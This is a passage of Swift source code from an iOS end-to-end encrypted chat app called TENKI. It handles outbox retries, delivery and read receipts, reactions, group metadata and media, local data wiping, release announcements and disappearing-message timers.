        flushingOutbox = true
        defer { flushingOutbox = false }
        // Keep queued messages until they are actually accepted.
        var index = 0
        while index < outbox.count {
            var item = outbox[index]
            if isBlocked(item.peerId) || contact(item.peerId) == nil {
                outbox.remove(at: index)
                scheduleSave()
                continue
            }
            guard let peer = contact(item.peerId),
                  let boxText = peer.box,
                  let box = try? Base64URL.decode(boxText), box.count == 32,
                  let service = relayService(),
                  let replyBox = ensureRecvBox(item.peerId) else {
                index += 1
                continue
            }
            do {
                try await service.send(
                    payload: item.payload, to: item.peerId, box: box,
                    replyBox: replyBox, silent: item.silent, voip: item.voip
                )
                if !item.markMid.isEmpty {
                    markMessage(
                        item.peerId, mid: item.markMid, delivery: .delivered
                    )
                }
                outbox.remove(at: index)
                scheduleSave()
            } catch {
                item.attempts += 1
                outbox[index] = item
                index += 1
                scheduleSave()
            }
        }
    }

    private func markMessage(
        _ peerId: String, mid: String, delivery: ChatMessage.Delivery
    ) {
        guard var list = messagesByPeer[peerId],
              let index = list.firstIndex(where: { $0.id == mid }) else { return }
        // Never regress a read receipt back to delivered (or sent) when a
        // late send confirmation arrives.
        func rank(_ value: ChatMessage.Delivery) -> Int {
            switch value {
            case .sent: return 0
            case .delivered: return 1
            case .received: return 2
            case .read: return 3
            }
        }
        guard rank(delivery) >= rank(list[index].delivery) else { return }
        let now = Date()
        switch delivery {
        case .sent:
            break
        case .delivered:
            if list[index].relayAcceptedAt == nil {
                list[index].relayAcceptedAt = now
            }
        case .received:
            if list[index].deviceAckAt == nil { list[index].deviceAckAt = now }
        case .read:
            if list[index].deviceAckAt == nil { list[index].deviceAckAt = now }
            if list[index].readAt == nil { list[index].readAt = now }
        }
        list[index].delivery = delivery
        messagesByPeer[peerId] = list
        scheduleSave()
    }

    /// My receive mailbox for this peer (32 random bytes, base64url). The peer
    /// learns it from the `rb` stamped on my messages.
    private func ensureRecvBox(_ peerId: String) -> String? {
        if let existing = callContacts.first(where: { $0.id == peerId })?.recvBox {
            return existing
        }
        guard let index = contacts.firstIndex(where: { $0.id == peerId }) else {
            return nil
        }
        if let existing = contacts[index].recvBox { return existing }
        let box = Base64URL.encode(Self.randomBytes(32))
        contacts[index].recvBox = box
        scheduleSave()
        // The box was created after this contact was added, so the push
        // registration that ran back then did not include it. Without this the
        // peer's replies land on a mailbox the relay cannot map to this
        // device's token: the sender sees "sent" and the reply never wakes us.
        registerPushIfNeeded(force: true)
        return box
    }

    /// Simulated transport acknowledgements (the relay loop will drive these).
    // MARK: reactions

    /// Toggle one reaction. A user can hold at most one emoji per message:
    /// tapping the active emoji removes it, tapping another moves it.
    func toggleReaction(
        _ emoji: String, on message: ChatMessage, in peerId: String
    ) {
        guard (1...16).contains(emoji.count),
              let index = messagesByPeer[peerId]?.firstIndex(where: {
                  $0.id == message.id
              }) else { return }
        let me = myId
        var map = messagesByPeer[peerId]?[index].reactions ?? [:]
        let current = map.first(where: { $0.value.contains(me) })?.key
        let on = current != emoji
        for key in Array(map.keys) {
            map[key]?.removeAll { $0 == me }
            if map[key]?.isEmpty == true { map.removeValue(forKey: key) }
        }
        if on {
            map[emoji, default: []].append(me)
        }
        messagesByPeer[peerId]?[index].reactions = map.isEmpty ? nil : map
        scheduleSave()
        let target = message.mine
            ? message.id
            : (message.remoteId ?? message.id)
        let payload = ReactionMessage(mid: target, e: emoji, on: on)
        if let json = try? payload.toPayloadJSON() {
            transmit(json, to: peerId, markMid: "", silent: true)
        }
    }

    /// The emoji this device currently has on a message, if any.
    func myReaction(on message: ChatMessage) -> String? {
        message.reactions?.first(where: { $0.value.contains(myId) })?.key
    }

    /// Owner-only group rename, fanned out to every member as a silent control
    /// message.
    func renameGroup(_ gid: String, to rawName: String) {
        let name = rawName.trimmingCharacters(in: .whitespacesAndNewlines)
        guard !name.isEmpty, name.count <= 64,
              let index = groups.firstIndex(where: { $0.id == gid }),
              groups[index].ownerId == myId else { return }
        groups[index].name = name
        scheduleSave()
        broadcastGroupMeta(gid)
    }

    /// Owner-only: update the name, description and avatar, then tell every
    /// member. Clients that predate the extra fields ignore them.
    func setGroupMeta(
        _ gid: String,
        name: String? = nil,
        desc: String? = nil,
        avatar: UIImage? = nil,
        removeAvatar: Bool = false
    ) {
        guard let index = groups.firstIndex(where: { $0.id == gid }),
              groups[index].ownerId == myId else { return }
        if let name {
            let trimmed = name.trimmingCharacters(in: .whitespacesAndNewlines)
            if !trimmed.isEmpty, trimmed.count <= 64 {
                groups[index].name = trimmed
            }
        }
        if let desc {
            groups[index].desc = String(
                desc.trimmingCharacters(in: .whitespacesAndNewlines).prefix(200)
            )
        }
        if removeAvatar {
            groups[index].avatarB64 = nil
        } else if let avatar, let encoded = Self.groupAvatarBase64(avatar) {
            groups[index].avatarB64 = encoded
        }
        scheduleSave()
        broadcastGroupMeta(gid)
    }

    private static func sanitizedGroupAvatar(_ encoded: String) -> String? {
        guard let data = Data(base64Encoded: encoded),
              let image = MediaStore.decodedImage(data, maxPixel: 128) else {
            return nil
        }
        return groupAvatarBase64(image)
    }

    /// 96 pt JPEG (about 6-9 KB) stays inside one encrypted envelope.
    private static func groupAvatarBase64(_ image: UIImage) -> String? {
        let side: CGFloat = 96
        let format = UIGraphicsImageRendererFormat.default()
        format.scale = 1
        format.opaque = true
        let square = UIGraphicsImageRenderer(
            size: CGSize(width: side, height: side), format: format
        ).image { _ in
            let scale = max(side / image.size.width, side / image.size.height)
            let size = CGSize(
                width: image.size.width * scale,
                height: image.size.height * scale
            )
            image.draw(
                in: CGRect(
                    x: (side - size.width) / 2,
                    y: (side - size.height) / 2,
                    width: size.width,
                    height: size.height
                )
            )
        }
        guard let data = square.jpegData(compressionQuality: 0.6),
              data.count <= 12_000 else { return nil }
        return data.base64EncodedString()
    }

    private func broadcastGroupMeta(_ gid: String) {
        guard let index = groups.firstIndex(where: { $0.id == gid }) else { return }
        let group = groups[index]
        let payload = GroupRenameMessage(
            gid: gid,
            name: group.name,
            desc: group.desc,
            av: group.avatarB64
        )
        guard let json = try? payload.toPayloadJSON() else { return }
        for member in group.memberIds {
            transmit(json, to: member, markMid: "", silent: true)
        }
    }

    private func markMessagesReceived(_ peerId: String, ids: [String]) {
        guard !ids.isEmpty, var list = messagesByPeer[peerId] else { return }
        let wanted = Set(ids)
        var changed = false
        for i in list.indices where list[i].mine && wanted.contains(list[i].id) {
            if list[i].delivery == .sent || list[i].delivery == .delivered {
                list[i].delivery = .received
                if list[i].deviceAckAt == nil { list[i].deviceAckAt = Date() }
                changed = true
            }
        }
        guard changed else { return }
        messagesByPeer[peerId] = list
        scheduleSave()
    }

    /// Apply the exact ids the peer acknowledged. Opening my own chat must
    /// never call this; only an inbound `read` receipt can.
    private func markMessagesRead(_ peerId: String, ids: [String]) {
        guard !ids.isEmpty, var list = messagesByPeer[peerId] else { return }
        let wanted = Set(ids)
        var changed = false
        for i in list.indices where list[i].mine && wanted.contains(list[i].id) {
            if list[i].delivery != .read {
                list[i].delivery = .read
                if list[i].deviceAckAt == nil { list[i].deviceAckAt = Date() }
                if list[i].readAt == nil { list[i].readAt = Date() }
                changed = true
            }
        }
        guard changed else { return }
        messagesByPeer[peerId] = list
        scheduleSave()
    }

    // MARK: message deletion

    /// Drop the sealed attachment belonging to a message that is leaving local
    /// storage. Without this, "delete" and disappearing messages removed the
    /// row but left the image/file readable in Application Support.
    private func discardMedia<S: Sequence>(_ messages: S)
    where S.Element == ChatMessage {
        for message in messages {
            if let name = message.mediaName { MediaStore.remove(name) }
        }
    }

    /// Delete attachment files that are no longer referenced. Legacy builds
    /// left images/files behind after a delete or TTL expiry.
    private func pruneOrphanMedia() {
        guard loaded else { return }
        var keep = Set<String>()
        for list in messagesByPeer.values {
            for message in list {
                if let name = message.mediaName { keep.insert(name) }
            }
        }
        for list in groupMessages.values {
            for message in list {
                if let name = message.mediaName { keep.insert(name) }
            }
        }
        for contact in contacts {
            if let name = contact.avatarFile { keep.insert(name) }
        }
        MediaStore.prune(keeping: keep)
    }

    /// Delete locally; for my own message the peer can be told to delete its
    /// copy too (`{"t":"del","ids":[mid]}`).
    func deleteMessage(_ message: ChatMessage, in peerId: String, everyone: Bool) {
        discardMedia([message])
        messagesByPeer[peerId]?.removeAll { $0.id == message.id }
        if let i = contacts.firstIndex(where: { $0.id == peerId }) {
            contacts[i].lastMessage = Self.previewText(of: messagesByPeer[peerId]?.last)
        }
        if everyone, message.mine {
            let payload = DeleteMessage(ids: [message.id])
            if let json = try? payload.toPayloadJSON() {
                transmit(json, to: peerId, markMid: "", silent: true)
            }
        }
        scheduleSave()
    }

    private static func previewText(of message: ChatMessage?) -> String {
        guard let message else { return "" }
        let body: String
        switch message.kind {
        case .text: body = message.body
        case .image: body = "画像"
        case .file: body = "ファイル"
        case .location: body = "位置情報"
        case .invite: body = "グループへの招待"
        }
        // Signal prefixes your own last message in the list.
        return message.mine ? "あなた: " + body : body
    }

    // MARK: group media

    func sendImage(toGroup groupId: String, data: Data) {
        guard let group = group(groupId), let name = MediaStore.saveImage(data) else {
            return
        }
        let mid = UUID().uuidString
        groupMessages[groupId, default: []].append(
            ChatMessage(
                id: mid, body: "", mine: true, ts: Date(),
                kind: .image, remoteId: mid, mediaName: name
            )
        )
        scheduleSave()
        guard let service = relayService(), let blob = Self.sealBlob(data) else {
            return
        }
        Task { [weak self] in
            guard let self else { return }
            do {
                let blobId = try await service.putBlob(
                    blob.ciphertext,
                    isolation: "g:" + groupId
                )
                let manifest = MediaManifest(
                    id: blobId, k: blob.key, n: blob.nonce,
                    mime: "image/jpeg", sz: Int64(data.count),
                    ts: Int64(Date().timeIntervalSince1970 * 1000)
                )
                try self.sendGroupManifest(
                    manifest, kind: "img", mid: mid, group: group
                )
            } catch {
                return
            }
        }
    }

    func sendFile(toGroup groupId: String, url: URL) {
        guard let group = group(groupId), let saved = MediaStore.saveFile(url),
              let blob = Self.sealBlob(saved.data) else { return }
        let mid = UUID().uuidString
        groupMessages[groupId, default: []].append(
            ChatMessage(
                id: mid, body: url.lastPathComponent, mine: true, ts: Date(),
                kind: .file, remoteId: mid, mediaName: saved.name,
                fileSize: saved.size
            )
        )
        scheduleSave()
        guard let service = relayService() else { return }
        let mime = UTType(filenameExtension: url.pathExtension)?.preferredMIMEType
            ?? "application/octet-stream"
        let original = url.lastPathComponent
        Task { [weak self] in
            guard let self else { return }
            do {
                let blobId = try await service.putBlob(
                    blob.ciphertext,
                    isolation: "g:" + groupId
                )
                let manifest = MediaManifest(
                    id: blobId, k: blob.key, n: blob.nonce, name: original,
                    mime: mime, sz: Int64(saved.data.count),
                    ts: Int64(Date().timeIntervalSince1970 * 1000)
                )
                try self.sendGroupManifest(
                    manifest, kind: "file", mid: mid, group: group
                )
            } catch {
                return
            }
        }
    }

    private func sendGroupManifest(
        _ manifest: MediaManifest,
        kind: String,
        mid: String,
        group: ChatGroup
    ) throws {
        let message = GroupMessage(
            gid: group.id,
            kind: kind,
            m: try manifest.manifestString(),
            n: displayName,
            sender: crypto.myId,
            ts: Int64(Date().timeIntervalSince1970 * 1000),
            mid: mid
        )
        let json = try message.toPayloadJSON()
        for member in group.memberIds where member != crypto.myId {
            transmit(json, to: member, markMid: "g:\(mid):\(member)")
        }
    }

    private func fetchGroupMedia(
        _ manifest: MediaManifest,
        groupId: String,
        kind: ChatMessage.Kind,
        senderId: String,
        senderName: String,
        remoteId: String?
    ) async {
        guard let service = relayService() else { return }
        guard let blob = try? await service.getBlob(
            id: manifest.id,
            isolation: "g:" + groupId
        ) else { return }
        guard let keyData = try? Base64URL.decode(manifest.k), keyData.count == 32,
              let nonceData = try? Base64URL.decode(manifest.n), nonceData.count == 12,
              let box = try? AES.GCM.SealedBox(combined: nonceData + blob),
              let plain = try? AES.GCM.open(box, using: SymmetricKey(data: keyData)) else {
            return
        }
        let savedName: String
        let savedSize: Int
        if kind == .image {
            guard let saved = MediaStore.saveImage(plain) else { return }
            savedName = saved
            savedSize = plain.count
        } else {
            guard let saved = MediaStore.saveFileData(
                plain, name: manifest.name ?? "file"
            ) else { return }
            savedName = saved.name
            savedSize = saved.size
        }
        appendGroupMessage(
            groupId,
            message: ChatMessage(
                id: UUID().uuidString,
                body: kind == .file ? (manifest.name ?? "ファイル") : "",
                mine: false,
                ts: inboundDate(manifest.ts),
                kind: kind,
                senderName: senderName,
                senderId: senderId,
                remoteId: remoteId,
                mediaName: savedName,
                fileSize: savedSize
            )
        )
    }

    /// Delete a group message locally, or for everyone when it is mine.
    func deleteGroupMessage(
        _ message: ChatMessage,
        in groupId: String,
        everyone: Bool = false
    ) {
        discardMedia([message])
        groupMessages[groupId]?.removeAll { $0.id == message.id }
        if everyone, message.mine, let group = group(groupId) {
            let payload = GroupDeleteMessage(
                gid: groupId,
                ids: [message.id],
                sender: crypto.myId,
                ts: Int64(Date().timeIntervalSince1970 * 1000)
            )
            if let json = try? payload.toPayloadJSON() {
                for member in group.memberIds where member != crypto.myId {
                    transmit(json, to: member, markMid: "")
                }
            }
        }
        scheduleSave()
    }

    /// Sender-provided time, clamped so a skewed clock cannot push a message
    /// into the future. Arrival time is the fallback.
    private func inboundDate(_ ms: Int64?) -> Date {
        guard let ms, ms > 0 else { return Date() }
        let sent = Date(timeIntervalSince1970: Double(ms) / 1000)
        let now = Date()
        return sent > now.addingTimeInterval(60) ? now : sent
    }

    /// Record an inbound message (will be called by the relay receive loop).
    func receive(
        from peerId: String,
        text: String,
        remoteId: String? = nil,
        replyId: String? = nil,
        replyName: String? = nil,
        replyText: String? = nil,
        sentAt: Date? = nil
    ) {
        guard !isBlocked(peerId) else { return }   // drop messages from blocked peers
        // A durable outbox can resend after a crash; never show the same wire
        // message twice.
        if let remoteId, !remoteId.isEmpty,
           messagesByPeer[peerId]?.contains(where: {
               $0.remoteId == remoteId
           }) == true {
            return
        }
        messagesByPeer[peerId, default: []].append(
            ChatMessage(
                id: UUID().uuidString, body: text, mine: false,
                ts: sentAt ?? Date(),
                replyTo: replyId, remoteId: remoteId,
                replyName: replyName, replyText: replyText
            )
        )
        noteIncoming(peerId, preview: text, notify: true)
    }

    func markRead(_ peerId: String) {
        // Receipts must never leave a backgrounded app. Signal only marks
        // read from a visible conversation in the foreground.
        guard UIApplication.shared.applicationState == .active else { return }
        NotificationManager.shared.cancelUnreadReminder(peerId: peerId)
        if let i = contacts.firstIndex(where: { $0.id == peerId }) {
            contacts[i].unread = 0
            updateBadge()
            scheduleSave()
        }
        sendReadReceipts(peerId)
    }

    /// Explicit "既読" from a notification action. The foreground guard in
    /// `markRead` exists to stop automatic receipts; a user tap is explicit.
    func markReadFromNotification(_ peerId: String) {
        NotificationManager.shared.cancelUnreadReminder(peerId: peerId)
        if let i = contacts.firstIndex(where: { $0.id == peerId }) {
            contacts[i].unread = 0
            updateBadge()
            scheduleSave()
        }
        sendReadReceipts(peerId)
    }

    /// Signal's read rule (`markVisibleMessagesAsRead`): the oldest rows are
    /// already behind the reader, so everything up to the bottom-most visible
    /// row counts as read. Nothing below that row is ever acknowledged, which
    /// is what stops a chat from looking read before it has been read.
    func markRead(_ peerId: String, throughIndex index: Int) {
        guard UIApplication.shared.applicationState == .active,
              activePeer == peerId, index >= 0,
              let list = messagesByPeer[peerId], !list.isEmpty else { return }
        NotificationManager.shared.cancelUnreadReminder(peerId: peerId)
        if let i = contacts.firstIndex(where: { $0.id == peerId }),
           contacts[i].unread != 0 {
            contacts[i].unread = 0
            updateBadge()
            scheduleSave()
        }
        let upper = min(index, list.count - 1)
        sendReadReceipts(peerId, upTo: upper)
    }

    /// Signal batches receipts: a burst of five photos produces one envelope,
    /// not five. Coalesce for 400 ms per peer, then send a single receipt.
    private func sendDeliveredReceipt(_ peerId: String, mid: String?) {
        guard let mid, !mid.isEmpty else { return }
        pendingDelivered[peerId, default: []].insert(mid)
        guard deliveredFlushTask == nil else { return }
        deliveredFlushTask = Task { [weak self] in
            try? await Task.sleep(nanoseconds: 400_000_000)
            guard let self else { return }
            await self.flushDeliveredReceipts()
        }
    }

    private func flushDeliveredReceipts() async {
        deliveredFlushTask = nil
        let pending = pendingDelivered
        pendingDelivered.removeAll()
        for (peerId, ids) in pending {
            let capped = Array(ids).sorted().prefix(200)
            guard !capped.isEmpty,
                  let json = try? DeliveredReceipt(
                      ids: Array(capped)
                  ).toPayloadJSON() else { continue }
            transmit(json, to: peerId, markMid: "", silent: true)
        }
    }

    /// Ack the peer's inbound mids once (Android sends `{"t":"read","ids":[]}`).
    /// `upTo` limits the acknowledgement to messages at or before that row,
    /// mirroring Signal's `beforeSortId`.
    private func sendReadReceipts(_ peerId: String, upTo: Int? = nil) {
        let enabled = UserDefaults.standard.object(
            forKey: "rm.readReceipts"
        ) as? Bool ?? true
        guard enabled else { return }
        let list = messagesByPeer[peerId] ?? []
        guard !list.isEmpty else { return }
        let upper = min(upTo ?? list.count - 1, list.count - 1)
        guard upper >= 0 else { return }
        let mids = list[0...upper]
            .filter { !$0.mine }
            .compactMap(\.remoteId)
            .filter { !$0.isEmpty && !sentReceipts.contains($0) }
        guard !mids.isEmpty else { return }
        let capped = Array(mids.prefix(500))
        sentReceipts.formUnion(capped)
        guard let json = try? ReadReceipt(ids: capped).toPayloadJSON() else {
            return
        }
        transmit(json, to: peerId, markMid: "", silent: true)
    }

    func markGroupRead(_ groupId: String) {
        NotificationManager.shared.cancelUnreadReminder(peerId: groupId)
        guard let index = groups.firstIndex(where: { $0.id == groupId }) else { return }
        groups[index].unread = 0
        updateBadge()
        scheduleSave()
    }

    /// Shared inbound bookkeeping: unread/notify, or immediate read if open.
    private func noteIncoming(
        _ peerId: String,
        preview: String,
        notify: Bool
    ) {
        // Signal suppresses notifications for the conversation that is on
        // screen, but read receipts are driven by the visible-row timer above.
        let isOpen = activePeer == peerId
            && UIApplication.shared.applicationState == .active
        if hiddenIds.contains(peerId) {
            setHidden(peerId, false)
        }
        if let i = contacts.firstIndex(where: { $0.id == peerId }) {
            contacts[i].lastMessage = preview
            if !isOpen { contacts[i].unread += 1 }
        }
        updateBadge()
        scheduleSave()
        // Read receipts come from the visible-row timer, not from arrival:
        // a message that lands while the reader is scrolled up must stay
        // unread until it is actually on screen (Signal's behaviour).
        if !isOpen, notify, isMuted(peerId) {
            NotificationManager.shared.scheduleUnreadReminder(
                peerId: peerId,
                name: contact(peerId)?.name ?? "TENKI"
            )
        } else if notify, UIApplication.shared.applicationState != .active {
            NotificationManager.shared.message(
                from: contact(peerId)?.name ?? "TENKI",
                preview: preview,
                peerId: peerId
            )
        }
    }

    // MARK: data deletion (this device only)

    /// Delete every message on this device, keeping contacts and the official feed.
    func clearAllMessages() {
        // Security-zone action while the app is PIN-locked: operate on the
        // sealed file directly instead of the (intentionally empty) memory.
        if persistenceEnabled, !loaded {
            guard var state = LocalStore.loadState() else { return }
            let keep = state.contacts.first { $0.official }?.id
            discardMedia(state.messages.filter { $0.key != keep }.values.flatMap { $0 })
            discardMedia(state.groupMessages.values.flatMap { $0 })
            state.messages = state.messages.filter { $0.key == keep }
            state.groupMessages.removeAll()
            for i in state.contacts.indices {
                state.contacts[i].lastMessage = ""
                state.contacts[i].unread = 0
            }
            LocalStore.save(state)
            pendingCallRecords.removeAll()
            return
        }
        let keep = contacts.first { $0.official }?.id
        discardMedia(messagesByPeer.filter { $0.key != keep }.values.flatMap { $0 })
        discardMedia(groupMessages.values.flatMap { $0 })
        messagesByPeer = messagesByPeer.filter { $0.key == keep }
        pendingCallRecords.removeAll()
        groupMessages.removeAll()
        for i in contacts.indices {
            contacts[i].lastMessage = ""
            contacts[i].unread = 0
        }
        for i in groups.indices {
            groups[i].unread = 0
        }
        updateBadge()
        scheduleSave()
    }

    /// Delete contacts and messages on this device. The peer's copy is untouched.
    /// Also used by the emergency passcode while the app is PIN-locked, so it
    /// edits the sealed file when the in-memory state is suspended.
    func clearAllContacts() {
        for contact in contacts where !contact.official {
            CallSeal.forget(uid: contact.id)
        }
        if persistenceEnabled, !loaded {
            guard var state = LocalStore.loadState() else { return }
            let keep = state.contacts.first { $0.official }?.id
            state.contacts.removeAll { !$0.official }
            state.messages = state.messages.filter { $0.key == keep }
            state.groups.removeAll()
            state.groupMessages.removeAll()
            state.pendingBoxes.removeAll()
            state.blocked.removeAll()
            LocalStore.save(state)
            callContacts.removeAll()
            pendingCallRecords.removeAll()
            return
        }
        let keep = contacts.first { $0.official }?.id
        discardMedia(messagesByPeer.filter { $0.key != keep }.values.flatMap { $0 })
        discardMedia(groupMessages.values.flatMap { $0 })
        contacts.removeAll { !$0.official }
        callContacts.removeAll()
        pendingCallRecords.removeAll()
        messagesByPeer = messagesByPeer.filter { $0.key == keep }
        groups.removeAll()
        groupMessages.removeAll()
        pendingBoxes.removeAll()
        blockedIds.removeAll()
        UserDefaults.standard.removeObject(forKey: mutedKey)
        UserDefaults.standard.removeObject(forKey: hiddenKey)
        updateBadge()
        scheduleSave()
    }

    /// Local display-name override; does not change the peer's own profile.
    func renameContact(_ peerId: String, to rawName: String) {
        let name = rawName.trimmingCharacters(in: .whitespacesAndNewlines)
        guard !name.isEmpty, name.count <= 64,
              let index = contacts.firstIndex(where: { $0.id == peerId }),
              !contacts[index].official else { return }
        contacts[index].name = name
        contacts[index].nameOverridden = true
        scheduleSave()
    }

    func removeContact(_ peerId: String) {
        guard !(contacts.first { $0.id == peerId }?.official ?? false) else { return }
        discardMedia(messagesByPeer[peerId] ?? [])
        contacts.removeAll { $0.id == peerId }
        callContacts.removeAll { $0.id == peerId }
        CallSeal.forget(uid: peerId)
        pendingCallRecords.removeAll { $0.peerId == peerId }
        messagesByPeer.removeValue(forKey: peerId)
        scheduleSave()
    }

    /// Full local wipe (duress / repeated wrong PIN). Includes the official feed.
    func wipeAllLocal() {
        stopEventChannel()
        contacts.removeAll()
        groups.removeAll()
        messagesByPeer.removeAll()
        groupMessages.removeAll()
        blockedIds.removeAll()
        mutedIds.removeAll()
        hiddenIds.removeAll()
        typingPeers.removeAll()
        typingClearTasks.values.forEach { $0.cancel() }
        typingClearTasks.removeAll()
        lastTypingSent.removeAll()
        pendingBoxes.removeAll()
        directoryBoxes.removeAll()
        lastDirectoryPublishAt = nil
        outbox.removeAll()
        callContacts.removeAll()
        pendingCallRecords.removeAll()
        pendingAvatar = nil
        publishingAvatar = false
        profileAnnounced = false
        saveTask?.cancel()
        lastRegisteredBoxes = []
        pushRegistered = false
        inviteGeneration += 1
        warmInviteRaw = nil
        warmInviteAt = nil
        prewarmingInvite = false
        UserDefaults.standard.removeObject(forKey: blockedKey)
        UserDefaults.standard.removeObject(forKey: mutedKey)
        UserDefaults.standard.removeObject(forKey: hiddenKey)
        LocalStore.wipe()
        MediaStore.clearAll()
        crypto.wipeLocalState()
        CallSeal.wipe()
        #if DEBUG
        auxHistory.removeAll()
        saveAuxHistory()
        auxResult = nil
        auxPending = false
        auxPendingPeer = nil
        auxPendingId = nil
        UserDefaults.standard.removeObject(forKey: Self.auxPendingKey)
        #endif
    }

    /// Start over with a brand-new identity in the same process. Used by the
    /// emergency passcode (random name + straight into the app) and by
    /// Settings → アカウントを消去 (empty name + onboarding). The old provider is
    /// discarded, so nothing from the previous account survives in memory.
    func recreateAccount(displayName newName: String) {
        // Remove this device token from every old mailbox before the identity
        // (and its receive boxes) is destroyed, otherwise old chats keep
        // pushing notifications to the new account.
        unregisterPush()
        pollTask?.cancel()
        pollTask = nil
        relayServiceInstance = nil
        relayTransport = nil
        relayFactory = nil
        activePeer = nil
        activeGroup = nil
        fastPeer = nil

        wipeAllLocal()
        crypto = CryptoProviderFactory.make()

        displayName = newName
        blockedIds = []
        mutedIds = []
        hiddenIds = []
        loaded = true
        seedOfficialIfNeeded()
        scheduleSave()
    }

    // MARK: official account (one-way broadcast, local only)

    private static let officialWelcome = """
    TENKI へようこそ。

    ・メッセージ・画像・ファイル・通話は端末間で暗号化されます。
    ・このアカウントは運営からのお知らせ用です。
    """


    private func seedOfficialIfNeeded() {
        if !contacts.contains(where: { $0.official }) {
            let official = Contact(id: "official", name: "TENKI", official: true)
            contacts.insert(official, at: 0)
            if let index = contacts.firstIndex(where: { $0.official }) {
                contacts[index].lastMessage = "ようこそ TENKI へ"
            }
        }

        // Keep the welcome text current on existing installs (the old copy
        // claimed location sharing that the app does not perform).
        let welcome = Self.officialWelcome
        if var list = messagesByPeer["official"],
           let index = list.firstIndex(where: { $0.id == "official-welcome" }) {
            if list[index].body != welcome {
                list[index].body = welcome
                messagesByPeer["official"] = list
            }
        } else if contacts.contains(where: { $0.official }) {
            messagesByPeer["official", default: []].append(
                ChatMessage(
                    id: "official-welcome",
                    body: welcome,
                    mine: false,
                    ts: Date().addingTimeInterval(-3600)
                )
            )
        }

        guard contacts.contains(where: { $0.official }) else { return }
        // Release notes are no longer hardcoded: the relay serves them, so a
        // new version reaches every install without an app update.
    }

    /// Pull release notes and file each new version into the official chat.
    /// Throttled to one fetch every six hours unless forced by a push.
    func syncAnnouncements(force: Bool = false) async {
        guard loaded, let transport = relayTransport else { return }
        if !force, Date().timeIntervalSince(lastAnnouncementAt) < 6 * 3600 {
            return
        }
        lastAnnouncementAt = Date()
        let client = RelayClient(transport: transport)
        guard let list = try? await client.announcements(), !list.isEmpty else {
            return
        }
        var changed = false
        var bump = false
        var notified = Set(
            UserDefaults.standard.stringArray(forKey: "rm.announcedVersions") ?? []
        )
        for item in list.sorted(by: { $0.at < $1.at }) {
            let mid = "announce-\(item.version)"
            let exists = messagesByPeer["official"]?.contains { $0.id == mid }
                ?? false
            if !exists {
                // Re-adding after a local wipe must not mark the chat unread
                // again; only a version this device has never seen counts.
                if !notified.contains(item.version) { bump = true }
                seedOfficialIfNeeded()
                messagesByPeer["official", default: []].append(
                    ChatMessage(
                        id: mid,
                        body: item.body,
                        mine: false,
                        ts: Date(
                            timeIntervalSince1970: TimeInterval(item.at)
                        )
                    )
                )
                changed = true
            }
            if !notified.contains(item.version) {
                notified.insert(item.version)
                AnnouncementNotifier.postIfBackground(version: item.version)
            }
        }
        UserDefaults.standard.set(
            Array(notified), forKey: "rm.announcedVersions"
        )
        if changed {
            if let index = contacts.firstIndex(where: { $0.official }) {
                contacts[index].lastMessage = "運営からのお知らせ"
                // A release note is worth a badge once: it asks for an
                // update, and re-adding it after a wipe must stay read.
                if bump { contacts[index].unread += 1 }
            }
            scheduleSave()
            persistNow()
        }
    }

    #if DEBUG
    /// Screenshot hook: drop a release note into the official chat without a
    /// network round trip (`-rm.demo 1 -rm.announce 1`).
    func seedDemoAnnouncement(version: String, body: String) {
        seedOfficialIfNeeded()
        let mid = "announce-\(version)"
        if messagesByPeer["official"]?.contains(where: { $0.id == mid }) == true {
            return
        }
        messagesByPeer["official", default: []].append(
            ChatMessage(
                id: mid,
                body: body,
                mine: false,
                ts: Date().addingTimeInterval(-600)
            )
        )
        if let index = contacts.firstIndex(where: { $0.official }) {
            contacts[index].lastMessage = "運営からのお知らせ"
            contacts[index].unread += 1
        }
        scheduleSave()
        persistNow()
    }
    #endif

    // MARK: disappearing messages

    func ttl(for peerId: String) -> Int {
        let stored = UserDefaults.standard.integer(
            forKey: "rm.ttl.\(peerId)"
        )
        guard stored > 0 else { return TTLFormat.defaultSeconds }
        return min(stored, TTLFormat.maxSeconds)
    }

    func setTTL(_ seconds: Int, for peerId: String) {
        // There is no "off": clamp every choice into [1 minute, 365 days].
        let clamped = min(
            max(seconds, TTLFormat.minSeconds), TTLFormat.maxSeconds
        )
        guard ttl(for: peerId) != clamped else { return }
        UserDefaults.standard.set(clamped, forKey: "rm.ttl.\(peerId)")
        purgeExpired(peerId)
        appendSystem(peerId, text: ttlSystemLabel(clamped))
        scheduleSave()
        // Keep both ends' expiry in step (Android sends `{"t":"ttl","ms":N}`).
        if let json = try? TtlMessage(ms: Int64(clamped) * 1000).toPayloadJSON() {
            transmit(json, to: peerId, markMid: "", silent: true)
        }
    }

    private func appendSystem(_ peerId: String, text: String) {
        messagesByPeer[peerId, default: []].append(
            ChatMessage(
                id: UUID().uuidString,
                body: text,
                mine: false,
                ts: Date(),
                system: true
            )
        )
        scheduleSave()
    }

    /// Local call history row shown in the chat after a call ends.
    func appendCallRecord(
        peerId: String,
        seconds: Int,
        outgoing: Bool,
        missed: Bool
    ) {
        guard contact(peerId) != nil else { return }
        let body: String
        if missed {
            body = outgoing ? "発信（応答なし）" : "不在着信"
        } else {
            let minutes = seconds / 60
            let secs = seconds % 60
            body = "通話（\(outgoing ? "発信" : "着信")） \(minutes):\(String(format: "%02d", secs))"
        }
        // While the app is PIN-locked the chat state is not loaded; queue the
        // row and merge it after unlock instead of touching the sealed store.
        guard loaded else {
            pendingCallRecords.append((peerId, body, Date()))
            return
        }
        messagesByPeer[peerId, default: []].append(
            ChatMessage(
                id: UUID().uuidString,
                body: body,
                mine: false,
                ts: Date(),
                system: true
            )
        )
        // The app may be suspended right after a background CallKit call ends;
        // persist the call record immediately instead of debouncing.
        persistNow()
    }

    private func ttlSystemLabel(_ seconds: Int) -> String {
        seconds == 0
            ? "消えるメッセージをオフにしました"
            : "消えるメッセージ: \(TTLFormat.label(seconds))"
    }

    func purgeExpired(_ peerId: String) {
        let seconds = ttl(for: peerId)
        guard seconds > 0, let list = messagesByPeer[peerId] else { return }
        let cutoff = Date().addingTimeInterval(-Double(seconds))
        let kept = list.filter { $0.ts > cutoff }
        if kept.count != list.count {
            discardMedia(list.filter { $0.ts <= cutoff })
            messagesByPeer[peerId] = kept
            if let i = contacts.firstIndex(where: { $0.id == peerId }) {
                contacts[i].lastMessage = Self.previewText(of: kept.last)
            }
            scheduleSave()
        }
    }

    /// Per-conversation disappearing timer for a group (local to this device).
    func setGroupTTL(_ seconds: Int, for groupId: String) {
        let clamped = min(
            max(seconds, TTLFormat.minSeconds), TTLFormat.maxSeconds
